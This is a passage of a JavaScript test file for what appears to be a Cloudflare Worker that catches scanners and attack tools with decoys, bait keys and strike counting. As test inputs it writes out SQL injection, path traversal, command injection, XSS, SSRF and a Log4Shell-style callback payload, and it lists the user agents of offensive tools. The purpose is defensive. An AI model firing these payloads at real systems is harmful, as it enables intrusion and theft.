}

// ---- Real visitors must not be blocked by mistake ----------------------------------------------
{
  const browser = { 'user-agent': 'Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) Safari/604.1',
    'accept-language': 'en-US', 'sec-fetch-site': 'none', 'sec-fetch-mode': 'navigate', 'sec-fetch-dest': 'document' };
  const flagged = (e, ip) => e.store.has('block:' + ip);
  const strikes = (e, ip) => parseInt(e.store.get('strikes:' + ip) || '0', 10);

  // Addresses browsers and phones ask for by themselves.
  let e = mk('block');
  for (let i = 0; i < 3; i++) await call(e, '/.well-known/appspecific/com.chrome.devtools.json', '94.0.0.1', { headers: browser });
  for (const p of ['/.well-known/change-password', '/.well-known/assetlinks.json', '/.well-known/apple-app-site-association', '/.well-known'])
    await call(e, p, '94.0.0.1', { headers: browser });
  ok('misses under /.well-known/ are not strikes', strikes(e, '94.0.0.1') === 0 && !flagged(e, '94.0.0.1'));
  await call(e, '/.well-known/security.txt', '94.0.0.2');
  await call(e, '/.well-knownx/a', '94.0.0.2');
  ok('security.txt and other dot paths still are', strikes(e, '94.0.0.2') === 2);

  // A real GraphQL endpoint that refuses a signed-out visitor.
  e = mk('block');
  originOverride = p => p === '/graphql' ? new Response('no', { status: 403 }) : null;
  for (let i = 0; i < 5; i++) await call(e, '/graphql', '94.0.1.1', { headers: browser });
  ok('a refusal from a real /graphql is not a strike', strikes(e, '94.0.1.1') === 0);
  originOverride = null;
  await call(e, '/graphql', '94.0.1.2');
  ok('a missing /graphql still is', strikes(e, '94.0.1.2') === 1);

  // Decoys on addresses that real sites use: the site is asked first.
  for (const p of ['/config.json', '/admin/login', '/wp-login.php']) {
    e = mk('block');
    originOverride = q => q === p ? new Response('real page', { status: 200 }) : null;
    let r = await call(e, p, '94.0.2.1', { headers: browser });
    ok(`${p}: a site that has it answers itself, nobody is flagged`, (await r.text()) === 'real page' && !flagged(e, '94.0.2.1'));
    originOverride = q => q === p ? new Response('staff only', { status: 403 }) : null;
    r = await call(e, p, '94.0.2.2', { headers: browser });
    ok(`${p}: a refusal by the site is passed on, not replaced`, (await r.text()) === 'staff only' && !flagged(e, '94.0.2.2'));
    originOverride = null;
    const before = originCalls;
    r = await call(e, p, '94.0.2.3');
    ok(`${p}: a site without it gets the decoy and the flag`, r.status === 200 && (await r.text()) !== 'nope' && flagged(e, '94.0.2.3'));
    ok(`${p}: the site is asked exactly once`, originCalls === before + 1);
    ok(`${p}: an allowlisted address sees the site's own 404`, (await call(e, p, '9.9.9.9')).status === 404);
  }
  e = mk('shadow');
  const first = await (await call(e, '/wp-login.php', '94.0.3.1')).text();
  const second = await (await call(e, '/wp-login.php', '94.0.3.1')).text();
  ok('shadow mode: the same decoy is served again to a flagged visitor', first.includes('loginform') && first === second);
  e = mk('block'); e.HONEY_PATHS = '/admin/login';
  originOverride = p => p === '/admin/login' ? new Response('real page', { status: 200 }) : null;
  await call(e, '/admin/login', '94.0.3.2');
  ok('a path the owner lists in HONEY_PATHS is always a decoy', flagged(e, '94.0.3.2'));
  originOverride = null;
  e = mk('block');
  e.GUARD.put = async () => { throw new Error('KV write limit'); };
  ok('KV write failure on a site-first decoy still answers', (await call(e, '/wp-login.php', '94.0.3.3')).status === 200);
  e = mk('block'); delete e.HONEY_SECRET;
  ok('no secret: a site-first decoy falls back to the site', (await call(e, '/wp-login.php', '94.0.3.4')).status === 404);

  // Another website makes a visitor's browser ask for a decoy.
  const image = { ...browser, 'sec-fetch-site': 'cross-site', 'sec-fetch-mode': 'no-cors', 'sec-fetch-dest': 'image' };
  e = mk('block');
  await call(e, '/.env', '94.0.4.1', { headers: image });
  await call(e, '/wp-login.php', '94.0.4.1', { headers: image });
  await call(e, '/.env', '94.0.4.1', { headers: { ...browser, 'sec-fetch-site': 'cross-site' } });
  await call(e, '/.env', '94.0.4.1', { headers: { ...image, 'sec-fetch-site': 'same-origin' } });
  for (const p of ['/a.sql', '/b.bak', '/c.zip', '/?u=http://169.254.169.254/']) await call(e, p, '94.0.4.1', { headers: image });
  ok('a picture or link on another site cannot get a visitor flagged', !flagged(e, '94.0.4.1') && strikes(e, '94.0.4.1') === 0);
  ok('and costs no KV write', e.puts === 0);
  await call(e, '/.env', '94.0.4.2', { headers: browser });
  ok('the same visitor opening the decoy directly is flagged', flagged(e, '94.0.4.2'));
  const key = /dg_live_[a-f0-9]{32}/.exec(await (await call(mk('block'), '/.env', '94.0.4.3')).text())[0];
  await call(e, '/?q=' + key, '94.0.4.4', { headers: image });
  const form = 'k=' + key;
  await call(e, '/contact', '94.0.4.4', { method: 'POST', body: form, headers: { ...browser, 'sec-fetch-site': 'cross-site', 'content-length': String(form.length) } });
  ok('bait another page put in the address or a form flags nobody', !flagged(e, '94.0.4.4'));
  await call(e, '/', '94.0.4.5', { headers: { ...image, authorization: 'Bearer ' + key } });
  ok('bait in a sign-in header flags whatever the fetch headers say', flagged(e, '94.0.4.5'));
  for (let i = 0; i < 3; i++) await call(e, '/', '94.0.4.6', { headers: { ...image, 'user-agent': 'sqlmap/1.8' } });
  ok('a self-named tool is counted whatever the fetch headers say', flagged(e, '94.0.4.6'));

  // One page with many dead pictures.
  e = mk('block');
  for (let i = 0; i < 80; i++) await call(e, `/img/${i}.jpg`, '94.0.5.1', { headers: { ...browser, 'sec-fetch-site': 'same-origin' } });
  ok('80 missing pictures are not path guessing', !flagged(e, '94.0.5.1'));
  for (let i = 0; i < 50; i++) await call(e, `/guess-${i}`, '94.0.5.2');
  ok('50 missing pages still are', flagged(e, '94.0.5.2'));

  // Same phone, same mobile network, different person.
  const cf = { asn: 22394, country: 'US', tlsVersion: 'TLSv1.3' };
  e = mk('block');
  await callCf(e, '/.env', '94.0.6.1', cf, browser);
  await callCf(e, '/old/brochure.zip', '94.0.6.2', cf, browser);
  ok('one dead link does not flag a stranger with the same phone and network', flagged(e, '94.0.6.1') && !flagged(e, '94.0.6.2'));
  await callCf(e, '/.env', '94.0.6.3', cf, { 'user-agent': 'Mozilla/5.0 (X11; Linux x86_64)' });
  await callCf(e, '/old/brochure.zip', '94.0.6.4', cf, { 'user-agent': 'Mozilla/5.0 (X11; Linux x86_64)' });
  ok('a tool that only claims to be a browser is still linked', flagged(e, '94.0.6.4'));
}

// ---- Rules adapted from ThreatDefence's collection (see RESEARCH.md) -------------------------------
{
  const chrome = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36';
  const strikes = (e, ip) => parseInt(e.store.get('strikes:' + ip) || '0', 10);
  const flagged = (e, ip) => e.store.has('block:' + ip);
  const reason = (e, ip) => JSON.parse(e.store.get('block:' + ip)).reason;
  const post = (e, path, ip, body, headers = {}) => call(e, path, ip,
    { method: 'POST', body, headers: { 'user-agent': chrome, 'content-length': String(body.length), ...headers } });
  const form = { 'content-type': 'application/x-www-form-urlencoded' };
  const realNow = Date.now;
  let t = realNow();
  Date.now = () => t;
  // A site that answers everything normally, so nothing here is a scanner-style miss.
  const siteOk = () => { originOverride = () => new Response('page', { status: 200 }); };
  siteOk();

  // One request of each kind.
  const ATTACK = {
    'file read': '/view?f=../../../../etc/passwd',
    'SQL injection': "/item?id=1'%20UNION%20SELECT%20name,2%20FROM%20users--",
    'request forgery': '/fetch?u=http://127.0.0.1:8080/',
    'command injection': '/ping?host=a;id',
    'script injection': '/search?q=%3Cscript%3Ealert(1)%3C/script%3E',
    'template injection': '/hello?name={{7*7}}',
  };
  const kinds = Object.keys(ATTACK);

  // Three kinds of attack within a minute.
  let e = mk('block');
  for (const k of ['file read', 'SQL injection', 'request forgery']) await call(e, ATTACK[k], '96.0.0.1', { headers: { 'user-agent': chrome } });
  ok('three kinds of attack in a minute are one strike, though the site answers 200', strikes(e, '96.0.0.1') === 1);
  ok('and never a flag by themselves', !flagged(e, '96.0.0.1'));
  for (let round = 0; round < 2; round++) for (const k of ['script injection', 'command injection', 'template injection'])
    await call(e, ATTACK[k], '96.0.0.1', { headers: { 'user-agent': chrome } });
  ok('a third round of three flags', flagged(e, '96.0.0.1') && /3 kinds of attack \(command injection, script injection, template injection\)/.test(reason(e, '96.0.0.1')));
  for (let i = 0; i < kinds.length; i++) {
    e = mk('block');
    const others = kinds.filter(k => k !== kinds[i]).slice(0, 2);
    for (const k of [kinds[i], ...others]) await call(e, ATTACK[k], '96.0.0.2');
    ok(`${kinds[i]} counts as a kind`, strikes(e, '96.0.0.2') === 1);
  }
  e = mk('block');
  const unsigned = btoa('{"alg":"none"}').replace(/=/g, '') + '.e30.';
  e.UNSIGNED_TOKEN = 'on';
  for (const p of [ATTACK['file read'], ATTACK['SQL injection'], '/me?token=' + unsigned]) await call(e, p, '96.0.0.3');
  ok('an unsigned token is a kind too, and the request is still one strike', strikes(e, '96.0.0.3') === 1);

  e = mk('block');
  for (let i = 0; i < 8; i++) await call(e, `/item?id=${i}'%20UNION%20SELECT%201--`, '96.0.1.1');
  ok('one kind sent eight times is not counted', strikes(e, '96.0.1.1') === 0);
  await call(e, ATTACK['file read'], '96.0.1.1');
  ok('nor are two kinds', strikes(e, '96.0.1.1') === 0);
  e = mk('block');
  for (const k of kinds.slice(0, 5)) { await call(e, ATTACK[k], '96.0.1.2'); t += 40000; }
  ok('kinds 40 seconds apart are not counted', strikes(e, '96.0.1.2') === 0);
  e = mk('block');
  for (const [i, k] of kinds.slice(0, 3).entries()) await call(e, ATTACK[k], '96.0.1.' + (10 + i));
  ok('three visitors with one kind each are not added up', [10, 11, 12].every(n => strikes(e, '96.0.1.' + n) === 0));
  // The first request of a common database tool carries three kinds at once.
  e = mk('block');
  const firewallCheck = '/item?id=1&x=1%20AND%201%3D1%20UNION%20ALL%20SELECT%201%2CNULL%2C%27%3Cscript%3Ealert%28%22XSS%22%29%3C%2Fscript%3E%27%2Ctable_name%20FROM%20information_schema.tables%20WHERE%202%3E1--%2F%2A%2A%2F%3B%20EXEC%20xp_cmdshell%28%27cat%20..%2F..%2F..%2Fetc%2Fpasswd%27%29%23';
  await call(e, firewallCheck, '96.0.1.3');
  ok('one request with three kinds in it is not counted', strikes(e, '96.0.1.3') === 0);
  // Someone writes about attacks in a form that saves itself every ten seconds.
  e = mk('block');
  const article = JSON.stringify({ text: 'Try ../../etc/passwd, then 1 UNION SELECT 2, then <script>alert(1)</script> and {{7*7}}.' });
  for (let i = 0; i < 60; i++) { await post(e, '/drafts/7', '96.0.1.4', article); t += 10000; }
  ok('an article about attacks saved sixty times is not counted', strikes(e, '96.0.1.4') === 0);

  // In a body, and hidden under %-codes.
  e = mk('block');
  await post(e, '/login', '96.0.2.1', 'user=admin%27+OR+%271%27%3D%271&pass=x', form);
  await post(e, '/api/import', '96.0.2.1', JSON.stringify({ url: 'http://169.254.169.254/latest/meta-data/' }));
  await post(e, '/api/render', '96.0.2.1', JSON.stringify({ template: '${7*7}' }));
  ok('attacks in a form or JSON body count', strikes(e, '96.0.2.1') === 1);
  e = mk('block');
  for (const p of ['/view?f=%252e%252e%252f%252e%252e%252fetc%252fpasswd', "/item?a=%zz&id=1'%20or%20'1'='1", '/x?q=%3Csvg%20onload%3Dx()%3E'])
    await call(e, p, '96.0.2.2');
  ok('double encoding and a broken %-code do not hide an attack', strikes(e, '96.0.2.2') === 1);

  // Ordinary requests that look a little like attacks (most of them from the rules' own test list).
  // With two real kinds next to them they must not make a third.
  const signed = { authorization: 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV' };
  const ordinary = [
    '/search?q=union+square+hotels', '/search?q=how+to+select+from+two+tables', '/docs/sql/select-union-all.html',
    '/blog/2026/05/sleep-hygiene-tips', '/products?sort=price&order=asc&id=1042&page=3', '/search?q=2+and+2=4',
    '/api/v1/items?filter=price+gt+10+and+stock+gt+0', '/login?next=/account/orders', '/cart?items=1;2;3',
    '/oauth/authorize?client_id=abc&redirect_uri=https://app.example.org/callback&state=xyz&scope=openid+profile',
    '/redirect?url=https://www.example.org/pricing', '/api/proxy?url=http://docs.example.org/page',
    '/static/js/../css/site.css', '/files/etc/readme.txt', '/wiki/Passwd_(command)', '/articles?title=The+script+of+Hamlet',
    '/search?q=%3Cdiv%3E+vs+%3Cspan%3E', '/report?range=2026-01-01|2026-12-31', '/calc?expr=7*7', '/template?name={{username}}',
    '/img?src=/images/logo.png&onerror=fallback', '/users;id=42/profile', '/a?b=1&&c=2', '/notes?text=cat+/+dog',
    '/rock-and-roll', '/size?w=10+or+12', '/api/items?query=%7B%0A%20%20id%0A%20%20name%0A%7D',
  ];
  const bodies = [
    ['/login', "user=o%27brien&pass=correct+horse", form], ['/search', 'q=rock+and+roll+1+or+2', form],
    ['/comment', 'text=I+tried+SELECT+*+FROM+users+and+it+worked', form],
    ['/api/render', '{"template":"Hello {{ user.name }}, you have ${count} new messages","lang":"en"}'],
    ['/api/links', '{"url":"https://www.example.org/a?b=../c","title":"relative link"}'],
    ['/graphql', 'query {\n  items(filter: { price_gt: 10 }) {\n    id\n    name\n  }\n}', { 'content-type': 'application/graphql' }],
  ];
  for (const [one, two] of [[0, 1], [2, 3], [4, 5]]) {
    e = mk('block');
    await call(e, ATTACK[kinds[one]], '96.0.3.1');
    for (const p of ordinary) await call(e, p, '96.0.3.1', { headers: { 'user-agent': chrome, ...signed } });
    for (const [p, b, h] of bodies) await post(e, p, '96.0.3.1', b, h);
    await call(e, ATTACK[kinds[two]], '96.0.3.1');
    ok(`33 ordinary requests next to a ${kinds[one]} and a ${kinds[two]} do not make a third kind`, strikes(e, '96.0.3.1') === 0);
  }
  e = mk('block');
  for (const k of kinds) await call(e, ATTACK[k], '96.0.3.2', { headers: { 'user-agent': chrome, 'sec-fetch-site': 'cross-site', 'sec-fetch-dest': 'image' } });
  ok('attacks another website makes a browser send are not counted', strikes(e, '96.0.3.2') === 0);
  e = mk('block'); e.ATTACK_MIX = 'off';
  for (const k of kinds) await call(e, ATTACK[k], '96.0.3.3');
  ok('ATTACK_MIX = "off" switches it off', strikes(e, '96.0.3.3') === 0);
  e = mk('shadow');
  for (let i = 0; i < 3; i++) for (const k of kinds.slice(0, 3)) await call(e, ATTACK[k], '96.0.3.4');
  ok('the flag is logged without what was sent', flagged(e, '96.0.3.4') && !/passwd|UNION/.test(e.store.get('block:96.0.3.4')));
  ok('shadow mode still serves the page', (await call(e, '/pricing', '96.0.3.4')).status === 200);
  e = mk('block');
  for (const [what, text] of Object.entries({ img: '<img', union: 'union/*', quote: "' or 1", dots: '..%2f', codes: '%25', brace: '{{7' })) {
    const start = performance.now();
    await call(e, '/x?q=' + text.repeat(Math.floor(15000 / text.length)), '96.0.3.5');
    await post(e, '/x', '96.0.3.5', text.repeat(Math.floor(8000 / text.length)));
    ok(`a long hostile text (${what}) does not use up the CPU time`, performance.now() - start < 150);
  }

  // An AI agent's page reader, then an attack from the same visitor.
  const readers = ['Claude-User (claude-code/2.1.0; +https://support.anthropic.com/)', 'QwenCode/0.4 (linux; x64)', 'KimiCLI/1.2', 'opencode/latest/1.0/cli'];
  for (const ua of readers) {
    e = mk('block');
    await call(e, '/pricing', '96.0.4.1', { headers: { 'user-agent': ua } });
    t += 1200000;
    await call(e, ATTACK['SQL injection'], '96.0.4.1', { headers: { 'user-agent': 'curl/8.5.0' } });
    await call(e, ATTACK['file read'], '96.0.4.1', { headers: { 'user-agent': 'curl/8.5.0' } });
    ok(`${ua.split('/')[0]} reading a page, then attacks: one strike in ten minutes`, strikes(e, '96.0.4.1') === 1);
  }
  e = mk('block');
  for (let i = 0; i < 30; i++) await call(e, '/docs/' + i + '/intro', '96.0.4.2', { headers: { 'user-agent': readers[0] } });
  ok('reading pages with an AI agent alone is not counted', strikes(e, '96.0.4.2') === 0);
  t += 3700000;
  await call(e, ATTACK['file read'], '96.0.4.2');
  ok('nor is an attack more than an hour later', strikes(e, '96.0.4.2') === 0);
  e = mk('block');
  const four = [readers[1], 'curl/8.5.0', 'python-requests/2.32'];
  for (let i = 0; i < 21; i++) await call(e, '/pricing', '96.0.4.3', { headers: { 'user-agent': four[i % 3] } });
  ok('a page reader is one of the client kinds in a mix', strikes(e, '96.0.4.3') === 1);
  e = mk('block');
  const cut = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36';
  for (let i = 0; i < 21; i++) await call(e, '/pricing', '96.0.4.4', { headers: { 'user-agent': [cut, 'curl/8.5.0', 'python-requests/2.32'][i % 3] } });
  ok('so is a browser name cut off in the middle', strikes(e, '96.0.4.4') === 1);
  e = mk('block');
  for (let i = 0; i < 21; i++) await call(e, '/pricing', '96.0.4.5', { headers: { 'user-agent': [chrome, 'curl/8.5.0', 'python-requests/2.32'][i % 3] } });
  ok('a whole one is not', strikes(e, '96.0.4.5') === 0);

  // Collecting the API descriptions.
  e = mk('block');
  for (const p of ['/robots.txt', '/openapi.json', '/v3/api-docs']) await call(e, p, '96.0.5.1');
  ok('three site and API descriptions without a page part are one strike', strikes(e, '96.0.5.1') === 1);
  for (const p of ['/sitemap.xml', '/swagger.json', '/graphql', '/graphiql']) await call(e, p, '96.0.5.1');
  ok('at most one in ten minutes', strikes(e, '96.0.5.1') === 1);
  for (const p of ['/robots.txt', '/sitemap.xml', '/', '/pricing', '/about']) await call(e, p, '96.0.5.2');
  ok('a search engine reading robots.txt and the sitemap is not counted', strikes(e, '96.0.5.2') === 0);
  for (const p of ['/docs', '/assets/swagger-ui.css', '/openapi.json', '/swagger.json', '/graphql']) await call(e, p, '96.0.5.3');
  ok('a browser showing the API documentation is not counted', strikes(e, '96.0.5.3') === 0);
  for (let i = 0; i < 9; i++) await call(e, ['/openapi.json', '/graphql'][i % 2], '96.0.5.4');
  ok('an API client using one description and GraphQL is not counted', strikes(e, '96.0.5.4') === 0);
  for (const p of ['/robots.txt', '/openapi.json', '/swagger.json']) { await call(e, p, '96.0.5.5'); t += 160000; }
  ok('three descriptions spread over more than five minutes are not counted', strikes(e, '96.0.5.5') === 0);
  e = mk('block'); e.API_DOCS = 'off';
  for (const p of ['/robots.txt', '/openapi.json', '/v3/api-docs']) await call(e, p, '96.0.5.6');
  ok('API_DOCS = "off" switches it off', strikes(e, '96.0.5.6') === 0);

  // Guessing with thinking pauses: two requests, a pause of eight seconds, two more.
  const think = async (e, ip, { gap = 8000, paths = i => '/guess/' + i, headers = {} } = {}) => {
    for (let i = 0; i < 14; i++) { await call(e, paths(i), ip, { headers }); t += i % 2 ? gap : 200; }
  };
  originOverride = null; // everything but / and /pricing is 404 again
  e = mk('block');
  await think(e, '96.0.6.1');
  ok('paths guessed in bursts with thinking pauses are one strike', strikes(e, '96.0.6.1') === 1);
  await think(e, '96.0.6.1');
  ok('at most one in ten minutes', strikes(e, '96.0.6.1') === 1);
  await think(e, '96.0.6.2', { gap: 200 });
  ok('no pauses: not this pattern', strikes(e, '96.0.6.2') === 0);
  await think(e, '96.0.6.3', { headers: { referer: 'https://site.test/' } });
  ok('a visitor whose browser names the page it came from is not counted', strikes(e, '96.0.6.3') === 0);
  await think(e, '96.0.6.4', { paths: i => `/img/${i}.jpg` });
  ok('a slow page with dead pictures is not counted', strikes(e, '96.0.6.4') === 0);
  await think(e, '96.0.6.5', { paths: () => '/health-check' });
  ok('a monitor asking for one path is not counted', strikes(e, '96.0.6.5') === 0);
  siteOk();
  await think(e, '96.0.6.6', { paths: i => '/article/about-' + 'abcdefghijklmn'[i] });
  ok('a search engine or an app reading pages that exist is not counted', strikes(e, '96.0.6.6') === 0);
  originOverride = null;
  e = mk('block'); e.THINK_PAUSES = 'off';
  await think(e, '96.0.6.7');
  ok('THINK_PAUSES = "off" switches it off', strikes(e, '96.0.6.7') === 0);
  siteOk();

  // Callback services.
  e = mk('block');
  await call(e, '/fetch?u=https://c5x9.oast.fun/a', '96.0.7.1');
  await post(e, '/api/import', '96.0.7.1', JSON.stringify({ url: 'http://k2.oastify.com' }));
  await call(e, '/pricing', '96.0.7.1', { headers: { 'user-agent': '${jndi:ldap://z.interact.sh/a}' } });
  ok('three requests with a callback address (URL, body, header) flag', flagged(e, '96.0.7.1') && /callback service/.test(reason(e, '96.0.7.1')));
  for (const p of ['/blog/oast.fun-explained', '/search?q=interact.sh', '/go?to=https://toast.fun/', '/u?x=https://a.oast.funding/', '/go?to=https://webhook.site/abc'])
    await call(e, p, '96.0.7.2');
  ok('pages about such a service and other addresses are not counted', strikes(e, '96.0.7.2') === 0);

  // Names and marks of further frameworks.
  const names = ['Cybermes/2.1 (Recon Crawler)', 'Mozilla/5.0 (compatible; PensarBot/1.0)', 'pensar-apex', 'decepticon-http-sandbox/1', 'NyxStrike/2.0',
    'xalgorix', 'Mozilla/5.0 pentesterflow/0.3', 'pentest-ai/1.4 (+https://pentestai.xyz)', 'RedAmon', 'ARIA-X/1.0 (authorized security research)',
    'LuaN1aoAgent/1.0', 'Mozilla/5.0 (Compatible Exploit)', 'numasec-appsec-probe/1', 'Mozilla/5.0 (recon-agent)', 'Mozilla/5.0 Chrome/<CHROME_VER> Safari/537.36',
    'BountyForge/1.0', 'NeuroSploit/3.0', 'aiscan', 'Security-HTTP-Framework/1.0'];
  e = mk('block');
  for (const [i, ua] of names.entries()) await call(e, '/pricing', '96.0.8.' + (i + 1), { headers: { 'user-agent': ua } });
  ok(`${names.length} default names of further frameworks count as one strike each`, names.every((_, i) => strikes(e, '96.0.8.' + (i + 1)) === 1));
  for (const ua of [chrome, 'Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)', 'okhttp/4.12.0', 'AutoPtimizer/1.0', 'aiscanner-app/2.0',
    'raptor-client/1.0', 'nebula-sync/2', 'Pentest-aid-news/1.0', 'opencode/1.0', 'facebookexternalhit/1.1'])
    await call(e, '/pricing', '96.0.8.100', { headers: { 'user-agent': ua } });
  ok('ordinary clients with similar names are not', strikes(e, '96.0.8.100') === 0);
  e = mk('block');
  await call(e, '/search?q=nrsplt_8841', '96.0.9.1');
  await post(e, '/signup', '96.0.9.1', 'name=__openhack_test_1', form);
  await call(e, '/pricing', '96.0.9.1', { headers: { 'x-neurosploit-scan': '1' } });
  ok('a framework\'s own test mark counts though the site answered 200', flagged(e, '96.0.9.1') && reason(e, '96.0.9.1').includes('self-named'));
  for (const p of ['/blog/redamon-review', '/blog/xalgorix-and-numasec-compared', '/search?q=neurosploit', '/tags/blitzstrike', '/captain-ptaico'])
    await call(e, p, '96.0.9.2');
  ok('a page or a search about one of the tools is not counted', strikes(e, '96.0.9.2') === 0);

  // Further decoys and misses.
  originOverride = null;
  for (const p of ['/.claude/.credentials.json', '/.config/claude/.credentials.json', '/.claude/settings.json', '/.claude/settings.local.json',
    '/.claude/mcp.json', '/.cursor/mcp_config.json', '/.mcp/config.json']) {
    e = mk('block');
    const res = await call(e, p, '96.0.10.1');
    const text = await res.text();
    const parsed = JSON.parse(text);
    const key = /sk-ant-\w+-([A-Za-z0-9]{40})/.exec(text)?.[1] || /dg_live_[a-f0-9]{32}/.exec(text)[0];
    await call(e, '/api/me', '96.0.10.2', { headers: { authorization: 'Bearer ' + key } });
    ok(`${p} is a decoy with a key in it that is recognised later`, res.status === 200 && !!parsed && flagged(e, '96.0.10.1') &&
      /first handed to 96\.0\.10\.1/.test(reason(e, '96.0.10.2')));
  }
  e = mk('block');
  for (const p of ['/shop/.git/HEAD', '/old/site/.svn/entries', '/wp-config.php.save']) await call(e, p, '96.0.11.1');
  ok('version-control folders at any depth and editor backups count as misses', flagged(e, '96.0.11.1'));
  e = mk('block');
  for (const p of ['/ApiRemoting30/WebService.asmx', '/ServerSyncWebService/ServerSyncWebService.asmx', '/api/mcp']) await call(e, p, '96.0.11.2');
  ok('so do the update-server services and one more AI address', flagged(e, '96.0.11.2'));
  e = mk('block');
  for (const p of ['/assets', '/sse', '/api/mcpherson', '/digit/head', '/a.github/readme']) await call(e, p, '96.0.11.3');
  ok('similar ordinary addresses do not', strikes(e, '96.0.11.3') === 0);
  Date.now = realNow;
}

// ---- Counting while KV lags behind, and settings that make no sense ------------------------------
{
  // Workers KV caches "nothing there" for up to a minute, so a fresh strike may not be readable.
  let e = mk('block');
  e.GUARD.get = async () => null;
  for (let i = 0; i < 3; i++) await call(e, '/x.bak', '95.0.0.1');
  ok('strikes add up while KV still answers with the old value', (await call(e, '/', '95.0.0.1')).status === 403);

  // A strike kept in memory while over budget must not hide the newer one in KV.
  const realNow = Date.now;
  let t = realNow();
  Date.now = () => t;
  e = mk('block'); e.KV_WRITES_PER_MINUTE = '0';
  await call(e, '/x.bak', '95.0.0.2');
  e.KV_WRITES_PER_MINUTE = '1000';
  await call(e, '/x.bak', '95.0.0.2');
  t += 61000; // the short copy has gone, KV is read again
  await call(e, '/x.bak', '95.0.0.2');
  ok('a strike counted over budget and later ones in KV add up', (await call(e, '/', '95.0.0.2')).status === 403);
  t += 61000;
  e.store.delete('block:95.0.0.2');
  ok('deleting the KV record lifts a flag within a minute', (await call(e, '/', '95.0.0.2')).status !== 403);

  for (const [set, seconds] of [['abc', 3600], ['5', 60], ['7200', 7200]]) {
    e = mk('block'); e.BLOCK_SECONDS = set;
    let ttl;
    e.GUARD.put = async (k, v, o) => { if (k.startsWith('block:')) ttl = o.expirationTtl; };
    await call(e, '/.env', '95.0.0.3');
    ok(`BLOCK_SECONDS = "${set}" flags for ${seconds} seconds`, ttl === seconds);
  }
  Date.now = realNow;

  e = mk('block'); e.HONEY_SECRET = '';
  ok('an empty HONEY_SECRET serves no bait', (await call(e, '/.env', '95.0.0.4')).status === 404);
  ok('and says so in the log', logged.some(l => l.event === 'error' && /HONEY_SECRET is not set/.test(l.error)));

  e = mk('block');
  await call(e, '/.env', '95.0.0.5');
  ok('a refusal is never cached', (await call(e, '/', '95.0.0.5')).headers.get('cache-control') === 'no-store');

  e = mk('block');
  const start = performance.now();
  await call(e, '/' + 'z'.repeat(15000), '95.0.0.6');
  ok('a very long address does not use up the CPU time', performance.now() - start < 150);
}

// A write to a decoy file is refused like a web server refuses it; decoy pages still take a POST.
{
  let e = mk('block');
  for (const [m, ip] of [['POST', '96.0.0.1'], ['PUT', '96.0.0.2'], ['PATCH', '96.0.0.3'], ['DELETE', '96.0.0.4']]) {
    const w = await call(e, '/.env', ip, { method: m });
    const text = await w.text();
    ok(m + ' to a decoy file answers 405 with the allowed methods', w.status === 405 && w.headers.get('allow') === 'GET, HEAD');
    ok(m + ' to a decoy file gets no bait', !/dg_live_|[a-f0-9]{20}/.test(text));
    ok(m + ' to a decoy file still flags the visitor', (await call(e, '/pricing', ip)).status === 403);
  }
  ok('a refused write to a decoy file stores no bait record',
    ![...e.store.keys()].some(k => k.startsWith('bait:')));

  e = mk('block');
  ok('POST to a file decoy listed in HONEY_PATHS is refused too', (await call(e, '/backup.sql', '96.0.0.5', { method: 'POST' })).status === 405);
  ok('POST to a decoy Git file is refused', (await call(e, '/.git/head', '96.0.0.6', { method: 'POST' })).status === 405);
  ok('POST to the decoy sign-in page still answers 200', (await call(e, '/internal/admin', '96.0.0.7', { method: 'POST' })).status === 200);
  ok('POST to the decoy WordPress sign-in still answers 200', (await call(e, '/wp-login.php', '96.0.0.8', { method: 'POST' })).status === 200);
  ok('POST to the decoy API route still answers 200 with a key',
    /dg_live_[a-f0-9]{32}/.test(await (await call(e, '/api/v1/admin/keys', '96.0.0.9', { method: 'POST' })).text()));
  ok('POST to the decoy Java settings listing still answers 200', (await call(e, '/actuator/env', '96.0.0.10', { method: 'POST' })).status === 200);
  ok('GET on a decoy file is unchanged', /dg_live_[a-f0-9]{32}/.test(await (await call(e, '/.env', '96.0.0.11')).text()));

  e = mk('shadow');
  await call(e, '/.env', '96.0.0.12');
  ok('shadow mode: a flagged visitor\'s write to a decoy file is refused as well',
    (await call(e, '/.env', '96.0.0.12', { method: 'DELETE' })).status === 405);
  const before = originCalls;
  await call(e, '/.env', '96.0.0.13', { method: 'PUT' });
  ok('a write to a decoy file never reaches the site', originCalls === before);
}

// Decoy ASP.NET settings file (/web.config and its backup copy)
{
  let e = mk('block');
  let r = await call(e, '/web.config', '97.0.0.1');
  const xml = await r.text();
  ok('web.config decoy answers 200 as XML with a file date',
    r.status === 200 && r.headers.get('content-type') === 'application/xml' && !!r.headers.get('last-modified'));
  ok('web.config decoy has the file\'s shape: connection string, settings, machine keys',
    xml.startsWith('<?xml') && xml.includes('<connectionStrings>') && xml.includes('<appSettings>') &&
    /<machineKey validationKey="[A-F0-9]{128}" decryptionKey="[A-F0-9]{64}"/.test(xml) && xml.trimEnd().endsWith('</configuration>'));
  const key = /dg_live_[a-f0-9]{32}/.exec(xml)?.[0];
  const pw = /Password=([a-f0-9]{20});/.exec(xml)?.[1];
  ok('web.config decoy carries a bait key and a bait password', !!key && !!pw && xml.includes(`value="${pw}"`));
  ok('asking for the web.config decoy flags the visitor at once', (await call(e, '/pricing', '97.0.0.1')).status === 403);
  ok('one KV record covers the bait in it', e.store.get('bait:' + pw.slice(0, 12)) === '97.0.0.1');

  const used = await call(e, '/pricing', '97.0.0.2', { headers: { authorization: 'Bearer ' + key } });
  ok('the key from the web.config decoy is caught when another address uses it',
    used.status === 403 && e.store.has('block:97.0.0.2'));
  const form = 'user=sa&password=' + pw;
  const tried = await call(e, '/login', '97.0.0.3', { method: 'POST', body: form,
    headers: { 'content-length': String(form.length) } });
  ok('the password from the web.config decoy is caught when another address submits it',
    tried.status === 403 && e.store.has('block:97.0.0.3'));

  const other = await (await call(e, '/web.config', '97.0.0.4')).text();
  ok('machine keys are the same for every visitor of one install, bait is not',
    /validationKey="[A-F0-9]+"/.exec(other)[0] === /validationKey="[A-F0-9]+"/.exec(xml)[0] && !other.includes(key));
  const e2 = mk('block');
